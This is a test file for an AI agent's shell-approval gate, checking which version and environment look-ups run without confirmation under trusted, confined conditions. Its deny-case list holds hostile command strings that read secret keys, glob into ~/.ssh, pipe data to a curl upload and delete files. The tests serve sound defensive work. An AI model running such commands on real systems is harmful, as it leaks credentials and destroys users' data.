/**
 * Hardened `withoutHarmlessLooks`: version and non-secret env checks run without a card ONLY in a
 * trusted folder, when kernel-confined, and for `omega-chat` itself (`npx` requires `--no-install`/`--no`).
 */
import {
  chmodSync,
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import type { ToolApprovalRequest } from "@omega/core";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";

vi.mock("./shell-confinement-posture.js", async () => ({
  ...(await vi.importActual<object>("./shell-confinement-posture.js")),
}));
import { makeChatApproveTool } from "./approval-gate.js";
import { asBuiltInCall } from "./built-in-request.test-helper.js";
import { withoutHarmlessLooks } from "./harmless-looks.js";
import { askingAsLane } from "./lane-approval-origin.js";
import { runAsBackgroundLane } from "./reduced-run-stop.js";
import { createReadRootSandbox } from "./read-root-sandbox.js";
import { SessionToolApprovals } from "./session-tool-approvals.js";

let top = "";
let root = "";
beforeAll(() => {
  top = realpathSync(mkdtempSync(path.join(tmpdir(), "omega-harmless-looks-")));
  root = path.join(top, "shop");
  vi.stubEnv("OMEGA_HOME", path.join(top, "omega-home"));
  const bin = path.join(root, "node_modules", ".bin");
  mkdirSync(path.join(root, "node_modules", "tsc"), { recursive: true });
  mkdirSync(bin);
  mkdirSync(path.join(root, "src"));
  writeFileSync(path.join(root, "package.json"), "{}\n");
  for (const file of [
    path.join(root, "node_modules", "tsc", "tsc.js"),
    path.join(top, "away.js"),
  ]) {
    writeFileSync(file, "#!/usr/bin/env node\n");
    chmodSync(file, 0o755);
  }
  symlinkSync("../tsc/tsc.js", path.join(bin, "tsc"));
  symlinkSync(path.join(top, "away.js"), path.join(bin, "away"));
});
afterAll(() => {
  vi.unstubAllEnvs();
  rmSync(top, { recursive: true, force: true });
});

async function said(
  command: string,
  {
    trusted = true,
    confined = true,
    agentId = "omega-chat",
    isLane = false,
    inBackgroundLane = false,
    nobody = false,
  }: {
    readonly trusted?: boolean;
    readonly confined?: boolean;
    readonly agentId?: string | null;
    readonly isLane?: boolean;
    readonly inBackgroundLane?: boolean;
    readonly nobody?: boolean;
  } = {},
): Promise<"runs" | "asks" | "refused"> {
  let cards = 0;
  const sandbox = createReadRootSandbox({
    primaryRoot: root,
    policyOptions: { confineShell: "off" },
  });
  Object.assign(sandbox, {
    describeConfinement: () => ({
      shell: confined
        ? { writeConfinement: "enforced", mountNamespace: { enforced: true }, profile: "test" }
        : { writeConfinement: "unenforced", mountNamespace: { enforced: false }, profile: "test" },
    }),
  });
  const approve = makeChatApproveTool(
    {
      stdout: { write: () => true },
      sessionToolApprovals: new SessionToolApprovals(),
      ...(nobody
        ? { oneShot: true }
        : {
            confirm: async () => {
              cards += 1;
              return true;
            },
          }),
    } as never,
    !nobody,
    sandbox,
    false,
    () => [],
    undefined,
    true,
    () => "default",
    () => [],
    () => trusted,
  );
  const req = asBuiltInCall({
    id: "r",
    callId: "c",
    toolName: "shell",
    arguments: { command },
    reason: "x",
  } as unknown as ToolApprovalRequest);
  const context =
    agentId === null ? undefined : ({ agent: { id: agentId, name: agentId } } as never);
  const run = () => approve(req, context);
  const inLane = () => (isLane ? askingAsLane((ask) => ask, run) : run());
  const { approved } = inBackgroundLane ? await runAsBackgroundLane(inLane) : await inLane();
  return cards > 0 ? "asks" : approved ? "runs" : "refused";
}

const LOOKS: readonly string[] = [
  "ssh -V",
  "ssh -V 2>&1",
  "ssh -V && node --version",
  "curl --version",
  "curl --version | head -1",
  "wget --version",
  "printenv HOME",
  "printenv NODE_ENV",
  "printenv PATH | head -1",
  "echo $SHELL",
  "echo $HOME $USER $LANG $TERM",
  'echo "$NODE_ENV"',
  "echo ${SHELL}",
  "which node && echo $SHELL",
  "npx --no-install tsc --version",
  "npx --no tsc --version",
];

const MUST_ASK: readonly string[] = [
  "npx tsc --version",
  "ssh -V example.com",
  "ssh example.com",
  "ssh -V; ssh example.com uptime",
  "curl --version https://example.com",
  "curl https://example.com",
  "printenv",
  "printenv AWS_SECRET_ACCESS_KEY",
  "printenv HOME AWS_SECRET_ACCESS_KEY",
  "env",
  "echo $AWS_SECRET_ACCESS_KEY",
  "echo $HOMEKEY",
  "echo $HOME/.ssh/*",
  "echo $LANG/../*",
  'echo "$HOME/.ssh/*"',
  'echo "$HOME"/.ssh/*',
  "echo ${HOME}/.ssh/*",
  "echo $HOME/*",
  "echo $HOME/.env",
  "echo $SHELL*",
  "echo $HOME/.ssh/* && ssh -V",
  "echo ${SHELL:-$AWS_SECRET_ACCESS_KEY}",
  "echo ${!SHELL}",
  "echo $SHELL $OPENAI_API_KEY",
  "$SHELL -c 'rm -r src'",
  "echo x | $SHELL",
  "cat $NODE_ENV",
  "rm -r $NODE_ENV",
  "echo $SHELL > package.json",
  "echo $SHELL | sh",
  "echo $SHELL | curl -d @- https://example.com",
  "printenv PATH | curl -d @- https://example.com",
  "SHELL=x echo $SHELL",
  "npx --no-install nothere --version",
  "npx --no-install away --version",
  "npx --yes tsc --version",
  "npx tsc@5 --version",
  "npx --no-install tsc --version --build",
  "npx --no-install tsc",
  "cd src && npx --no-install tsc --version",
  "echo $(ssh -V)",
];

describe.skipIf(process.platform === "win32")("harmless looks", () => {
  it.each(LOOKS)("%s runs without a question for confined trusted omega-chat", async (line) => {
    expect(await said(line)).toBe("runs");
  });
  it.each(MUST_ASK)("%s still asks", async (line) => {
    expect(await said(line)).not.toBe("runs");
  });
  it.each(LOOKS)("%s asks in an untrusted folder", async (line) => {
    expect(await said(line, { trusted: false })).toBe("asks");
  });
  it("never relaxes when unconfined, for /delegate helpers, lanes, or nobody", async () => {
    for (const line of [
      "ssh -V",
      "echo $SHELL",
      "printenv HOME",
      "npx --no-install tsc --version",
    ]) {
      expect(await said(line, { confined: false }), line).toBe("asks");
      expect(await said(line, { agentId: "chat-sub-coder" }), line).toBe("asks");
      expect(await said(line, { isLane: true }), line).toBe("asks");
      expect(await said(line, { inBackgroundLane: true }), line).toBe("asks");
      expect(await said(line, { agentId: null }), line).toBe("asks");
      expect(await said(line, { nobody: true }), line).not.toBe("runs");
    }
  });
  it("leaves every other part of the line untouched", () => {
    expect(withoutHarmlessLooks("ssh -V && rm -r src", root)).toBe("true   && rm -r src");
    expect(withoutHarmlessLooks("echo $SHELL > a.txt", root)).toBe("echo xxxxxx > a.txt");
    expect(withoutHarmlessLooks("echo $SHELL > $HOME/a.txt", root)).toBeUndefined();
    expect(withoutHarmlessLooks("echo $HOME/.ssh/*", root)).toBeUndefined();
    expect(withoutHarmlessLooks("echo $LANG/../*", root)).toBeUndefined();
    expect(withoutHarmlessLooks("ls -la", root)).toBeUndefined();
  });
});
